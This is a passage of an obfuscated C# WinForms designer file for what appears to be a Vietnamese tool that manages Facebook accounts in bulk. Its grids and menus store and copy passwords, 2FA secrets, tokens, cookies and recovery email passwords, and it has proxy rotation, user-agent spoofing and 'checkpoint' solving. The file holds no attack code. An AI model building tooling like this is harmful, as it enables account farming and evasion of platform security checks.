            this.txbUid = new System.Windows.Forms.ToolStripStatusLabel();
            this.lblUser = new System.Windows.Forms.ToolStripStatusLabel();
            this.D51CD119 = new System.Windows.Forms.ToolStripStatusLabel();
            this.AE18C730 = new System.Windows.Forms.ToolStripStatusLabel();
            this.lblDateExpried = new System.Windows.Forms.ToolStripStatusLabel();
            this.toolStripStatusLabel4 = new System.Windows.Forms.ToolStripStatusLabel();
            this.lblCountHighline = new System.Windows.Forms.ToolStripStatusLabel();
            this.toolStripStatusLabel5 = new System.Windows.Forms.ToolStripStatusLabel();
            this.lblCountSelect = new System.Windows.Forms.ToolStripStatusLabel();
            this.toolStripStatusLabel7 = new System.Windows.Forms.ToolStripStatusLabel();
            this.lblCountTotal = new System.Windows.Forms.ToolStripStatusLabel();
            this.B50434B6 = new System.Windows.Forms.ToolStripStatusLabel();
            this.C6021589 = new System.Windows.Forms.ToolStripStatusLabel();
            this.metroButton1 = new System.Windows.Forms.Button();
            this.panel2 = new System.Windows.Forms.Panel();
            this.E2BBBB90 = new System.Windows.Forms.Button();
            this.CFA08599 = new System.Windows.Forms.ComboBox();
            this.C994F02F = new WindowsFormsControlLibrary1.BunifuCustomTextbox();
            this.plQuanLyThuMuc = new System.Windows.Forms.Panel();
            this.F3B99CA2 = new System.Windows.Forms.ComboBox();
            this.label1 = new System.Windows.Forms.Label();
            this.button9 = new System.Windows.Forms.Button();
            this.label2 = new System.Windows.Forms.Label();
            this.cbbThuMuc = new System.Windows.Forms.ComboBox();
            this.panel1 = new System.Windows.Forms.Panel();
            this.bunifuGradientPanel1 = new Bunifu.Framework.UI.BunifuGradientPanel();
            this.statusStrip1 = new System.Windows.Forms.StatusStrip();
            this.E2353C8F = new System.Windows.Forms.DataGridView();
            this.cChose = new System.Windows.Forms.DataGridViewCheckBoxColumn();
            this.cStt = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cId = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cUid = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cPassword = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cFa2 = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cToken = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cCookies = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cEmail = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cEmail2 = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cPassMail = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cMailRecovery = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cPassMailRecovery = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cPhone = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cName = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cFollow = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cFriend = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cGroup = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cPage = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cPagePro5 = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cBirthday = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cGender = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cOAuth2 = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cUseragent = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cProxy = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cDateCreateAcc = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cAvatar = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cProfile = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cThuMuc = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cInteractEnd = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cInfo = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cGhiChu = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cStatus282 = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cLocation = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cHometown = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cCurrentCity = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cDating = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cAds = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cBM = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cWallPosts = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cFbBlock = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cJob = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cKichBan = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.cStatus = new System.Windows.Forms.DataGridViewTextBoxColumn();
            this.timer_0 = new System.Windows.Forms.Timer(this.components);
            this.button1 = new System.Windows.Forms.Button();
            this.D51628AA.SuspendLayout();
            this.D7361528.SuspendLayout();
            ((System.ComponentModel.ISupportInitialize)(this.picLanguage)).BeginInit();
            ((System.ComponentModel.ISupportInitialize)(this.pictureBox1)).BeginInit();
            this.B509E091.SuspendLayout();
            this.DA036314.SuspendLayout();
            this.panel2.SuspendLayout();
            this.plQuanLyThuMuc.SuspendLayout();
            this.panel1.SuspendLayout();
            this.statusStrip1.SuspendLayout();
            ((System.ComponentModel.ISupportInitialize)(this.E2353C8F)).BeginInit();
            this.SuspendLayout();
            // 
            // D51628AA
            // 
            this.D51628AA.Items.AddRange(new System.Windows.Forms.ToolStripItem[] {
            this.CF191116,
            this.B00A2BA4,
            this.toolStripMenuItem_31,
            this.toolStripMenuItem1,
            this.toolStripMenuItem_28,
            this.toolStripMenuItem_29,
            this.C39DC4BC,
            this.toolStripMenuItem_2,
            this.toolStripMenuItem_3,
            this.checkCookieToolStripMenuItem,
            this.toolStripMenuItem_7,
            this.E7300EAD,
            this.databaseToolStripMenuItem,
            this.mnuChucNang,
            this.chToolStripMenuItem,
            this.FD8D7991,
            this.profileToolStripMenuItem,
            this.dataBackupGroupToolStripMenuItem,
            this.giaiCheckpointToolStripMenuItem,
            this.toolStripMenuItem_6});
            this.D51628AA.Name = "ctmsAcc";
            this.D51628AA.Size = new System.Drawing.Size(201, 444);
            this.D51628AA.Opening += new System.ComponentModel.CancelEventHandler(this.A99A16BD);
            // 
            // CF191116
            // 
            this.CF191116.DropDownItems.AddRange(new System.Windows.Forms.ToolStripItem[] {
            this.toolStripMenuItem_4,
            this.liveToolStripMenuItem,
            this.tinhTrangToolStripMenuItem,
            this.toolStripMenuItem_8,
            this.B889E33A,
            this.toolStripMenuItem_27,
            this.C1AD6905});
            this.CF191116.Image = ((System.Drawing.Image)(resources.GetObject("CF191116.Image")));
            this.CF191116.Name = "CF191116";
            this.CF191116.Size = new System.Drawing.Size(200, 22);
            this.CF191116.Text = "Chọn";
            // 
            // toolStripMenuItem_4
            // 
            this.toolStripMenuItem_4.Image = ((System.Drawing.Image)(resources.GetObject("toolStripMenuItem_4.Image")));
            this.toolStripMenuItem_4.Name = "toolStripMenuItem_4";
            this.toolStripMenuItem_4.Size = new System.Drawing.Size(128, 22);
            this.toolStripMenuItem_4.Text = "Tất cả";
            this.toolStripMenuItem_4.Click += new System.EventHandler(this.toolStripMenuItem_4_Click);
            // 
            // liveToolStripMenuItem
            // 
            this.liveToolStripMenuItem.Image = ((System.Drawing.Image)(resources.GetObject("liveToolStripMenuItem.Image")));
            this.liveToolStripMenuItem.Name = "liveToolStripMenuItem";
            this.liveToolStripMenuItem.Size = new System.Drawing.Size(128, 22);
            this.liveToolStripMenuItem.Text = "Bôi đen";
            this.liveToolStripMenuItem.Click += new System.EventHandler(this.A287160E);
            // 
            // tinhTrangToolStripMenuItem
            // 
            this.tinhTrangToolStripMenuItem.Image = ((System.Drawing.Image)(resources.GetObject("tinhTrangToolStripMenuItem.Image")));
            this.tinhTrangToolStripMenuItem.Name = "tinhTrangToolStripMenuItem";
            this.tinhTrangToolStripMenuItem.Size = new System.Drawing.Size(128, 22);
            this.tinhTrangToolStripMenuItem.Text = "Tình trạng";
            // 
            // toolStripMenuItem_8
            // 
            this.toolStripMenuItem_8.Image = ((System.Drawing.Image)(resources.GetObject("toolStripMenuItem_8.Image")));
            this.toolStripMenuItem_8.Name = "toolStripMenuItem_8";
            this.toolStripMenuItem_8.Size = new System.Drawing.Size(128, 22);
            this.toolStripMenuItem_8.Text = "Trạng thái";
            this.toolStripMenuItem_8.Click += new System.EventHandler(this.E883C20E);
            // 
            // B889E33A
            // 
            this.B889E33A.Image = ((System.Drawing.Image)(resources.GetObject("B889E33A.Image")));
            this.B889E33A.Name = "B889E33A";
            this.B889E33A.Size = new System.Drawing.Size(128, 22);
            this.B889E33A.Text = "Theo Uid";
            this.B889E33A.Click += new System.EventHandler(this.BC818AB9);
            // 
            // toolStripMenuItem_27
            // 
            this.toolStripMenuItem_27.Image = ((System.Drawing.Image)(resources.GetObject("toolStripMenuItem_27.Image")));
            this.toolStripMenuItem_27.Name = "toolStripMenuItem_27";
            this.toolStripMenuItem_27.Size = new System.Drawing.Size(128, 22);
            this.toolStripMenuItem_27.Text = "Ghi chú";
            this.toolStripMenuItem_27.MouseEnter += new System.EventHandler(this.toolStripMenuItem_27_MouseEnter);
            // 
            // C1AD6905
            // 
            this.C1AD6905.Image = ((System.Drawing.Image)(resources.GetObject("C1AD6905.Image")));
            this.C1AD6905.Name = "C1AD6905";
            this.C1AD6905.Size = new System.Drawing.Size(128, 22);
            this.C1AD6905.Text = "Status 282";
            this.C1AD6905.MouseEnter += new System.EventHandler(this.B013C010);
            // 
            // B00A2BA4
            // 
            this.B00A2BA4.Image = ((System.Drawing.Image)(resources.GetObject("B00A2BA4.Image")));
            this.B00A2BA4.Name = "B00A2BA4";
            this.B00A2BA4.Size = new System.Drawing.Size(200, 22);
            this.B00A2BA4.Text = "Bỏ chọn tất cả";
            this.B00A2BA4.Click += new System.EventHandler(this.B00A2BA4_Click);
            // 
            // toolStripMenuItem_31
            // 
            this.toolStripMenuItem_31.Image = ((System.Drawing.Image)(resources.GetObject("toolStripMenuItem_31.Image")));
            this.toolStripMenuItem_31.Name = "toolStripMenuItem_31";
            this.toolStripMenuItem_31.Size = new System.Drawing.Size(200, 22);
            this.toolStripMenuItem_31.Text = "Ẩn dòng tích chọn";
            this.toolStripMenuItem_31.Click += new System.EventHandler(this.toolStripMenuItem_31_Click);
            // 
            // toolStripMenuItem1
            // 
            this.toolStripMenuItem1.Image = ((System.Drawing.Image)(resources.GetObject("toolStripMenuItem1.Image")));
            this.toolStripMenuItem1.Name = "toolStripMenuItem1";
            this.toolStripMenuItem1.Size = new System.Drawing.Size(200, 22);
            this.toolStripMenuItem1.Text = "Ẩn dòng không tích";
            this.toolStripMenuItem1.Click += new System.EventHandler(this.C383622B);
            // 
            // toolStripMenuItem_28
            // 
            this.toolStripMenuItem_28.Image = ((System.Drawing.Image)(resources.GetObject("toolStripMenuItem_28.Image")));
            this.toolStripMenuItem_28.Name = "toolStripMenuItem_28";
            this.toolStripMenuItem_28.Size = new System.Drawing.Size(200, 22);
            this.toolStripMenuItem_28.Text = "Nhập Proxy";
            this.toolStripMenuItem_28.Click += new System.EventHandler(this.toolStripMenuItem_28_Click);
            // 
            // toolStripMenuItem_29
            // 
            this.toolStripMenuItem_29.Image = ((System.Drawing.Image)(resources.GetObject("toolStripMenuItem_29.Image")));
            this.toolStripMenuItem_29.Name = "toolStripMenuItem_29";
            this.toolStripMenuItem_29.Size = new System.Drawing.Size(200, 22);
            this.toolStripMenuItem_29.Text = "Nhập Useragent";
            this.toolStripMenuItem_29.Click += new System.EventHandler(this.D727221A);
            // 
            // C39DC4BC
            // 
            this.C39DC4BC.DropDownItems.AddRange(new System.Windows.Forms.ToolStripItem[] {
            this.C41A1ABA,
            this.B29925BF,
            this.AEBA3BBA,
            this.cookieToolStripMenuItem,
            this.mailToolStripMenuItem,
            this.AC8D3F11,
            this.ACB954BC,
            this.uidPassToolStripMenuItem,
            this.EE340208,
            this.mailPassMailToolStripMenuItem,
            this.CC0C5BAB,
            this.toolStripMenuItem10,
            this.toolStripMenuItem15,
            this.uidPassTokenCookieToolStripMenuItem,
            this.uidPassTokenCookieMailPassMailToolStripMenuItem,
            this.A3941C33,
            this.useragentToolStripMenuItem1,
            this.AA388FB4,
            this.toolStripMenuItem_11});
            this.C39DC4BC.Image = ((System.Drawing.Image)(resources.GetObject("C39DC4BC.Image")));
            this.C39DC4BC.Name = "C39DC4BC";
            this.C39DC4BC.Size = new System.Drawing.Size(200, 22);
            this.C39DC4BC.Text = "Copy";
            // 
            // C41A1ABA
            // 
            this.C41A1ABA.Image = ((System.Drawing.Image)(resources.GetObject("C41A1ABA.Image")));
            this.C41A1ABA.Name = "C41A1ABA";
            this.C41A1ABA.Size = new System.Drawing.Size(289, 22);
            this.C41A1ABA.Text = "Uid";
            this.C41A1ABA.Click += new System.EventHandler(this.ABB7AC89);
            // 
            // B29925BF
            // 
            this.B29925BF.Image = ((System.Drawing.Image)(resources.GetObject("B29925BF.Image")));
            this.B29925BF.Name = "B29925BF";
            this.B29925BF.Size = new System.Drawing.Size(289, 22);
            this.B29925BF.Text = "Pass";
            this.B29925BF.Click += new System.EventHandler(this.B29925BF_Click);
            // 
            // AEBA3BBA
            // 
            this.AEBA3BBA.Image = ((System.Drawing.Image)(resources.GetObject("AEBA3BBA.Image")));
            this.AEBA3BBA.Name = "AEBA3BBA";
            this.AEBA3BBA.Size = new System.Drawing.Size(289, 22);
            this.AEBA3BBA.Text = "Token";
            this.AEBA3BBA.Click += new System.EventHandler(this.AEBA3BBA_Click);
            // 
            // cookieToolStripMenuItem
            // 
            this.cookieToolStripMenuItem.Image = ((System.Drawing.Image)(resources.GetObject("cookieToolStripMenuItem.Image")));
            this.cookieToolStripMenuItem.Name = "cookieToolStripMenuItem";
            this.cookieToolStripMenuItem.Size = new System.Drawing.Size(289, 22);
            this.cookieToolStripMenuItem.Text = "Cookie";
            this.cookieToolStripMenuItem.Click += new System.EventHandler(this.CA9813AF);
            // 
            // mailToolStripMenuItem
            // 
            this.mailToolStripMenuItem.Image = ((System.Drawing.Image)(resources.GetObject("mailToolStripMenuItem.Image")));
            this.mailToolStripMenuItem.Name = "mailToolStripMenuItem";
            this.mailToolStripMenuItem.Size = new System.Drawing.Size(289, 22);
            this.mailToolStripMenuItem.Text = "Email";
            this.mailToolStripMenuItem.Click += new System.EventHandler(this.mailToolStripMenuItem_Click);
            // 
            // AC8D3F11
            // 
            this.AC8D3F11.Image = ((System.Drawing.Image)(resources.GetObject("AC8D3F11.Image")));
            this.AC8D3F11.Name = "AC8D3F11";
            this.AC8D3F11.Size = new System.Drawing.Size(289, 22);
            this.AC8D3F11.Text = "2FA";
            this.AC8D3F11.Click += new System.EventHandler(this.AD3A2896);
            // 
            // ACB954BC
            // 
            this.ACB954BC.Image = ((System.Drawing.Image)(resources.GetObject("ACB954BC.Image")));
            this.ACB954BC.Name = "ACB954BC";
            this.ACB954BC.Size = new System.Drawing.Size(289, 22);
            this.ACB954BC.Text = "Mã bảo mật 6 số từ 2FA";
            this.ACB954BC.Click += new System.EventHandler(this.ACB954BC_Click);
            // 
            // uidPassToolStripMenuItem
            // 
            this.uidPassToolStripMenuItem.Image = ((System.Drawing.Image)(resources.GetObject("uidPassToolStripMenuItem.Image")));
            this.uidPassToolStripMenuItem.Name = "uidPassToolStripMenuItem";
            this.uidPassToolStripMenuItem.Size = new System.Drawing.Size(289, 22);
            this.uidPassToolStripMenuItem.Text = "Uid|Pass";
            this.uidPassToolStripMenuItem.Click += new System.EventHandler(this.CDB401BC);
            // 
            // EE340208
            // 
            this.EE340208.Image = ((System.Drawing.Image)(resources.GetObject("EE340208.Image")));
            this.EE340208.Name = "EE340208";
            this.EE340208.Size = new System.Drawing.Size(289, 22);
            this.EE340208.Text = "Uid|Pass|2Fa";
            this.EE340208.Click += new System.EventHandler(this.A4AC871D);
            // 
            // mailPassMailToolStripMenuItem
            // 
            this.mailPassMailToolStripMenuItem.Image = ((System.Drawing.Image)(resources.GetObject("mailPassMailToolStripMenuItem.Image")));
            this.mailPassMailToolStripMenuItem.Name = "mailPassMailToolStripMenuItem";
            this.mailPassMailToolStripMenuItem.Size = new System.Drawing.Size(289, 22);
            this.mailPassMailToolStripMenuItem.Text = "Mail|Pass mail";
            this.mailPassMailToolStripMenuItem.Click += new System.EventHandler(this.EC226515);
            // 
            // CC0C5BAB
            // 
            this.CC0C5BAB.Image = ((System.Drawing.Image)(resources.GetObject("CC0C5BAB.Image")));
            this.CC0C5BAB.Name = "CC0C5BAB";
            this.CC0C5BAB.Size = new System.Drawing.Size(289, 22);
            this.CC0C5BAB.Text = "Email|PassMail|MailKp";
            this.CC0C5BAB.Click += new System.EventHandler(this.C5145F82);
            // 
            // toolStripMenuItem10
            // 
            this.toolStripMenuItem10.Image = ((System.Drawing.Image)(resources.GetObject("toolStripMenuItem10.Image")));
            this.toolStripMenuItem10.Name = "toolStripMenuItem10";
            this.toolStripMenuItem10.Size = new System.Drawing.Size(289, 22);
            this.toolStripMenuItem10.Text = "Email|PassMail|MailKp|Pass MailKp";
            this.toolStripMenuItem10.Click += new System.EventHandler(this.toolStripMenuItem10_Click);
            // 
            // toolStripMenuItem15
            // 
            this.toolStripMenuItem15.Image = ((System.Drawing.Image)(resources.GetObject("toolStripMenuItem15.Image")));
            this.toolStripMenuItem15.Name = "toolStripMenuItem15";
            this.toolStripMenuItem15.Size = new System.Drawing.Size(289, 22);
            this.toolStripMenuItem15.Text = "Email|PassMail|Refresh_token|Client_id";
            this.toolStripMenuItem15.Click += new System.EventHandler(this.toolStripMenuItem15_Click);
            // 
            // uidPassTokenCookieToolStripMenuItem
            // 
            this.uidPassTokenCookieToolStripMenuItem.Image = ((System.Drawing.Image)(resources.GetObject("uidPassTokenCookieToolStripMenuItem.Image")));
            this.uidPassTokenCookieToolStripMenuItem.Name = "uidPassTokenCookieToolStripMenuItem";
            this.uidPassTokenCookieToolStripMenuItem.Size = new System.Drawing.Size(289, 22);
            this.uidPassTokenCookieToolStripMenuItem.Text = "Uid|Pass|Token|Cookie";
            this.uidPassTokenCookieToolStripMenuItem.Click += new System.EventHandler(this.uidPassTokenCookieToolStripMenuItem_Click);
            // 
            // uidPassTokenCookieMailPassMailToolStripMenuItem
            // 
            this.uidPassTokenCookieMailPassMailToolStripMenuItem.Image = ((System.Drawing.Image)(resources.GetObject("uidPassTokenCookieMailPassMailToolStripMenuItem.Image")));
            this.uidPassTokenCookieMailPassMailToolStripMenuItem.Name = "uidPassTokenCookieMailPassMailToolStripMenuItem";
            this.uidPassTokenCookieMailPassMailToolStripMenuItem.Size = new System.Drawing.Size(289, 22);
            this.uidPassTokenCookieMailPassMailToolStripMenuItem.Text = "Uid|Pass|Token|Cookie|Mail|Pass mail";
            this.uidPassTokenCookieMailPassMailToolStripMenuItem.Click += new System.EventHandler(this.uidPassTokenCookieMailPassMailToolStripMenuItem_Click);
            // 
            // A3941C33
            // 
            this.A3941C33.Image = ((System.Drawing.Image)(resources.GetObject("A3941C33.Image")));
            this.A3941C33.Name = "A3941C33";
            this.A3941C33.Size = new System.Drawing.Size(289, 22);
            this.A3941C33.Text = "Uid|Pass|Token|Cookie|Mail|Pass mail|2fa";
            this.A3941C33.Click += new System.EventHandler(this.A3941C33_Click);
            // 
            // useragentToolStripMenuItem1
            // 
            this.useragentToolStripMenuItem1.Image = ((System.Drawing.Image)(resources.GetObject("useragentToolStripMenuItem1.Image")));
            this.useragentToolStripMenuItem1.Name = "useragentToolStripMenuItem1";
            this.useragentToolStripMenuItem1.Size = new System.Drawing.Size(289, 22);
            this.useragentToolStripMenuItem1.Text = "Useragent";
            this.useragentToolStripMenuItem1.Click += new System.EventHandler(this.B4140A29);
            // 
            // AA388FB4
            // 
            this.AA388FB4.Image = ((System.Drawing.Image)(resources.GetObject("AA388FB4.Image")));
            this.AA388FB4.Name = "AA388FB4";
            this.AA388FB4.Size = new System.Drawing.Size(289, 22);
            this.AA388FB4.Text = "Proxy";
            this.AA388FB4.Click += new System.EventHandler(this.CF347AB7);
            // 
            // toolStripMenuItem_11
            // 
            this.toolStripMenuItem_11.Image = ((System.Drawing.Image)(resources.GetObject("toolStripMenuItem_11.Image")));
            this.toolStripMenuItem_11.Name = "toolStripMenuItem_11";
            this.toolStripMenuItem_11.Size = new System.Drawing.Size(289, 22);
            this.toolStripMenuItem_11.Text = "Other...";
            this.toolStripMenuItem_11.Click += new System.EventHandler(this.toolStripMenuItem_11_Click);
            // 
            // toolStripMenuItem_2
            // 
            this.toolStripMenuItem_2.DropDownItems.AddRange(new System.Windows.Forms.ToolStripItem[] {
            this.toolStripMenuItem_18,
            this.FFAC09B7});
            this.toolStripMenuItem_2.Image = ((System.Drawing.Image)(resources.GetObject("toolStripMenuItem_2.Image")));
            this.toolStripMenuItem_2.Name = "toolStripMenuItem_2";
            this.toolStripMenuItem_2.Size = new System.Drawing.Size(200, 22);
            this.toolStripMenuItem_2.Text = "Mở trình duyệt";
            // 
            // toolStripMenuItem_18
            // 
            this.toolStripMenuItem_18.Name = "toolStripMenuItem_18";
            this.toolStripMenuItem_18.Size = new System.Drawing.Size(181, 22);
            this.toolStripMenuItem_18.Text = "Tiến hành mở";
            this.toolStripMenuItem_18.Click += new System.EventHandler(this.D035E136);
            // 
            // FFAC09B7
            // 
            this.FFAC09B7.Name = "FFAC09B7";
            this.FFAC09B7.Size = new System.Drawing.Size(181, 22);
            this.FFAC09B7.Text = "Cài đặt cấu hình mở";
            this.FFAC09B7.Click += new System.EventHandler(this.FFAC09B7_Click);
            // 
            // toolStripMenuItem_3
            // 
            this.toolStripMenuItem_3.Image = ((System.Drawing.Image)(resources.GetObject("toolStripMenuItem_3.Image")));
            this.toolStripMenuItem_3.Name = "toolStripMenuItem_3";
            this.toolStripMenuItem_3.Size = new System.Drawing.Size(200, 22);
            this.toolStripMenuItem_3.Text = "Xóa tài khoản";
            this.toolStripMenuItem_3.Click += new System.EventHandler(this.AAAD9420);
            // 
            // checkCookieToolStripMenuItem
            // 
            this.checkCookieToolStripMenuItem.DropDownItems.AddRange(new System.Windows.Forms.ToolStripItem[] {
            this.D126AF35,
            this.checkInfoUIDToolStripMenuItem,
            this.checkInfoUidtokenTrungGianToolStripMenuItem,
            this.C2974C88,
            this.toolStripMenuItem_5,
            this.checkAvatarToolStripMenuItem,
            this.AF3E8E8A,
            this.toolStripMenuItem_13,
            this.checkProxyToolStripMenuItem});
            this.checkCookieToolStripMenuItem.Image = ((System.Drawing.Image)(resources.GetObject("checkCookieToolStripMenuItem.Image")));
            this.checkCookieToolStripMenuItem.Name = "checkCookieToolStripMenuItem";
            this.checkCookieToolStripMenuItem.Size = new System.Drawing.Size(200, 22);
            this.checkCookieToolStripMenuItem.Text = "Kiểm tra tài khoản";
            this.checkCookieToolStripMenuItem.Click += new System.EventHandler(this.checkCookieToolStripMenuItem_Click);
            // 
            // D126AF35
            // 
            this.D126AF35.Name = "D126AF35";
            this.D126AF35.Size = new System.Drawing.Size(251, 22);
            this.D126AF35.Text = "Check Wall";
            this.D126AF35.ToolTipText = "Không cần dùng token";
            this.D126AF35.Click += new System.EventHandler(this.D126AF35_Click);
            // 
            // checkInfoUIDToolStripMenuItem
            // 
            this.checkInfoUIDToolStripMenuItem.DropDownItems.AddRange(new System.Windows.Forms.ToolStripItem[] {
            this.toolStripMenuItem_25,
            this.toolStripMenuItem_26});
            this.checkInfoUIDToolStripMenuItem.Name = "checkInfoUIDToolStripMenuItem";
            this.checkInfoUIDToolStripMenuItem.Size = new System.Drawing.Size(251, 22);
            this.checkInfoUIDToolStripMenuItem.Text = "Check Info Uid";
            this.checkInfoUIDToolStripMenuItem.ToolTipText = "Không cần dùng token\r\nCập nhật thông tin: Họ tên, Giớ́i tính, [Email], [Bạn " +
    "bè], [Nhóm], [Ngày sinh]";
            // 
            // toolStripMenuItem_25
            // 
            this.toolStripMenuItem_25.Name = "toolStripMenuItem_25";
            this.toolStripMenuItem_25.Size = new System.Drawing.Size(190, 22);
            this.toolStripMenuItem_25.Text = "Không đổi IP";
            this.toolStripMenuItem_25.Click += new System.EventHandler(this.FF045794);
            // 
            // toolStripMenuItem_26
            // 
            this.toolStripMenuItem_26.Name = "toolStripMenuItem_26";
            this.toolStripMenuItem_26.Size = new System.Drawing.Size(190, 22);
            this.toolStripMenuItem_26.Text = "Sử dụng proxy đã gán";
            this.toolStripMenuItem_26.Click += new System.EventHandler(this.toolStripMenuItem_26_Click);
            // 
            // checkInfoUidtokenTrungGianToolStripMenuItem
            // 
            this.checkInfoUidtokenTrungGianToolStripMenuItem.Name = "checkInfoUidtokenTrungGianToolStripMenuItem";
            this.checkInfoUidtokenTrungGianToolStripMenuItem.Size = new System.Drawing.Size(251, 22);
            this.checkInfoUidtokenTrungGianToolStripMenuItem.Text = "Check Info Uid (token trung gian)";
            this.checkInfoUidtokenTrungGianToolStripMenuItem.Click += new System.EventHandler(this.checkInfoUidtokenTrungGianToolStripMenuItem_Click);
            // 
            // C2974C88
            // 
            this.C2974C88.Name = "C2974C88";
            this.C2974C88.Size = new System.Drawing.Size(251, 22);
            this.C2974C88.Text = "Check Token";
            this.C2974C88.Click += new System.EventHandler(this.C2974C88_Click);
            // 
            // toolStripMenuItem_5
            // 
            this.toolStripMenuItem_5.Name = "toolStripMenuItem_5";
            this.toolStripMenuItem_5.Size = new System.Drawing.Size(251, 22);
            this.toolStripMenuItem_5.Text = "Check Cookie";
            this.toolStripMenuItem_5.Click += new System.EventHandler(this.toolStripMenuItem_5_Click);
            // 
            // checkAvatarToolStripMenuItem
            // 
            this.checkAvatarToolStripMenuItem.DropDownItems.AddRange(new System.Windows.Forms.ToolStripItem[] {
            this.toolStripMenuItem_30,
            this.A60FF7B2});
            this.checkAvatarToolStripMenuItem.Name = "checkAvatarToolStripMenuItem";
            this.checkAvatarToolStripMenuItem.Size = new System.Drawing.Size(251, 22);
            this.checkAvatarToolStripMenuItem.Text = "Check Avatar";
            this.checkAvatarToolStripMenuItem.Click += new System.EventHandler(this.checkAvatarToolStripMenuItem_Click);
            // 
            // toolStripMenuItem_30
            // 
            this.toolStripMenuItem_30.Name = "toolStripMenuItem_30";
            this.toolStripMenuItem_30.Size = new System.Drawing.Size(190, 22);
            this.toolStripMenuItem_30.Text = "Không đổi IP";
            this.toolStripMenuItem_30.Click += new System.EventHandler(this.toolStripMenuItem_30_Click);
            // 
            // A60FF7B2
            // 
            this.A60FF7B2.Name = "A60FF7B2";
            this.A60FF7B2.Size = new System.Drawing.Size(190, 22);
            this.A60FF7B2.Text = "Sử dụng proxy đã gán";
            this.A60FF7B2.Click += new System.EventHandler(this.A60FF7B2_Click);
            // 
            // AF3E8E8A
            // 
            this.AF3E8E8A.Name = "AF3E8E8A";
            this.AF3E8E8A.Size = new System.Drawing.Size(251, 22);
            this.AF3E8E8A.Text = "Check Profile";
            this.AF3E8E8A.Click += new System.EventHandler(this.F383648F_Click);
            // 
            // toolStripMenuItem_13
            // 
            this.toolStripMenuItem_13.Name = "toolStripMenuItem_13";
            this.toolStripMenuItem_13.Size = new System.Drawing.Size(251, 22);
            this.toolStripMenuItem_13.Text = "Check Connect Hotmail";
            this.toolStripMenuItem_13.Click += new System.EventHandler(this.C3BFFB92);
            // 
            // checkProxyToolStripMenuItem
            // 
            this.checkProxyToolStripMenuItem.Name = "checkProxyToolStripMenuItem";
            this.checkProxyToolStripMenuItem.Size = new System.Drawing.Size(251, 22);
            this.checkProxyToolStripMenuItem.Text = "Check Proxy";
            this.checkProxyToolStripMenuItem.Click += new System.EventHandler(this.A93DE407);
            // 
            // toolStripMenuItem_7
            // 
            this.toolStripMenuItem_7.DropDownItems.AddRange(new System.Windows.Forms.ToolStripItem[] {
            this.A6386290,
            this.C4B4DE2D,
            this.AA9A433F,
            this.A21D630E,
            this.toolStripMenuItem_9,
            this.D538FAB6,
            this.E8BD0380,
            this.toolStripMenuItem17,
            this.BB26060A,
            this.useragentToolStripMenuItem,
            this.proxyToolStripMenuItem,
            this.D407A816,
            this.toolStripMenuItem_12,
            this.BE915C0A,
            this.E2307386,
            this.phoneToolStripMenuItem,
            this.toolStripMenuItem11,
            this.D6BBF4A9});
            this.toolStripMenuItem_7.Image = ((System.Drawing.Image)(resources.GetObject("toolStripMenuItem_7.Image")));
            this.toolStripMenuItem_7.Name = "toolStripMenuItem_7";
            this.toolStripMenuItem_7.Size = new System.Drawing.Size(200, 22);
            this.toolStripMenuItem_7.Text = "Cập nhật dữ liệu";
            // 
            // A6386290
            // 
            this.A6386290.Image = ((System.Drawing.Image)(resources.GetObject("A6386290.Image")));
            this.A6386290.Name = "A6386290";
            this.A6386290.Size = new System.Drawing.Size(179, 22);
            this.A6386290.Text = "Cập nhật hàng loạt";
            this.A6386290.Click += new System.EventHandler(this.C63110A9);
            // 
            // C4B4DE2D
            // 
            this.C4B4DE2D.Image = ((System.Drawing.Image)(resources.GetObject("C4B4DE2D.Image")));
            this.C4B4DE2D.Name = "C4B4DE2D";
            this.C4B4DE2D.Size = new System.Drawing.Size(179, 22);
            this.C4B4DE2D.Text = "Password";
            this.C4B4DE2D.Click += new System.EventHandler(this.C4B4DE2D_Click);
            // 
            // AA9A433F
            // 
            this.AA9A433F.Image = ((System.Drawing.Image)(resources.GetObject("AA9A433F.Image")));
            this.AA9A433F.Name = "AA9A433F";
            this.AA9A433F.Size = new System.Drawing.Size(179, 22);
            this.AA9A433F.Text = "Token";
            this.AA9A433F.Click += new System.EventHandler(this.AA9A433F_Click);
            // 
            // A21D630E
            // 
